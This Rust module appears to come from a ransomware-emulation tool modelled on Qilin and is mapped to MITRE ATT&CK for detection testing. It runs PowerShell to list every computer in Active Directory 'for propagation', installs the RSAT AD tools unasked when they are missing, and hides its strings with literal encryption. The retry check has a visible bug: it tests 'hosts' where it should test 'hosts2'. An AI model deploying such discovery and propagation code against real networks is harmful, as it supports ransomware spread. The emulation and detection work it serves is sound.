#![cfg(feature = "detections-only")]

use std::env;
use encryptliterals::{esl};
use crate::logging::{log_error, log_info};
use crate::proc::exec_program;

/**
 * adsweep:
 *      About:
 *          Executes PowerShell to import the ActiveDirectory module and use the "Get-ADComputer -Filter *"
 *          command to discover domain hosts for propagation.
 *      Result:
 *          String vector containing discovered hosts.
 *      MITRE ATT&CK Techniques:
 *          T1059.001: Command and Scripting Interpreter: PowerShell
 *          T1018: Remote System Discovery
 *      CTI:
 *          https://blog.talosintelligence.com/uncovering-qilin-attack-methods-exposed-through-multiple-cases/
 *          https://www.picussecurity.com/resource/blog/qilin-ransomware
 */
pub fn adsweep() -> Vec<String> {
    let hosts = match exec_program(&format!("{}", esl!("powershell")), &format!("{}", esl!("Import-Module ActiveDirectory; Get-ADComputer -Filter * | select-object -ExpandProperty DNSHostName"))) {
        Ok(o) => match String::from_utf8(o.stdout) {
            Ok(s) => s,
            Err(_) => {
                log_error(String::from(esl!("Unable to save stdout as string")));
                return vec![];
            }
        },
        Err(_) => {
            log_error(String::from(esl!("Unable to execute powershell AD sweep command")));
            return vec![];
        }
    };
    if hosts.is_empty() || hosts.contains("CommandNotFoundException") {
        log_error(String::from(esl!("Failed to perform AD host discovery: Installing RSAT-AD-Powershell module and trying again")));
        match exec_program(&format!("{}", esl!("powershell")), &format!("{}", esl!("ServerManagerCmd.exe -i RSAT-AD-PowerShell ; Install-WindowsFeature RSAT-AD-PowerShell ; Add-WindowsCapability -Online -Name 'RSAT.ActiveDirectory.DS-LDS.Tools~~~~0.0.1.0'"))) {
            Ok(_) => {},
            Err(_) => {
            log_error(String::from(esl!("Unable to execute powershell command to install RSAT-AD-PowerShell")));
            return vec![];
        }
        }
        let hosts2 = match exec_program(&format!("{}", esl!("powershell")), &format!("{}", esl!("Import-Module ActiveDirectory; Get-ADComputer -Filter * | select-object -ExpandProperty DNSHostName"))) {
            Ok(o) => match String::from_utf8(o.stdout) {
                Ok(s) => s,
                Err(_) => {
                    log_error(String::from(esl!("Unable to save stdout as string")));
                    return vec![];
                }
            },
            Err(_e) => {
                log_error(String::from(esl!("Unable to execute powershell AD sweep command second attempt")));
                return vec![];
            }
        };
        if hosts2.is_empty() || hosts.contains("CommandNotFoundException") {
            log_error(String::from(esl!("Failed to perform AD host discovery even after installaing module")));
            return vec![];
        } else {
            let hostlist: Vec<String> = hosts2.lines().map(str::trim).filter(|line| !line.is_empty()).map(String::from).collect();
            log_info(format!("{}{:#?}", esl!("Discovered AD hosts: "), hostlist));
            return hostlist;
        }
    } else {
        let hostlist: Vec<String> = hosts.lines().map(str::trim).filter(|line| !line.is_empty()).map(String::from).collect();
        log_info(format!("{}{:#?}", esl!("Discovered AD hosts: "), hostlist));
        return hostlist;
    }
    
}

pub fn get_temp_path() -> String {
    let key = format!("{}", esl!("temp"));
    match env::var(&key) {
        Ok(path) => {
            return path
        },
        Err(e) => { 
            log_error(format!("{}{:?}", esl!("Unable to resolve path to %temp%. Check environment variables. Output: "), e)); 
            return "".to_string();
        }
    };
}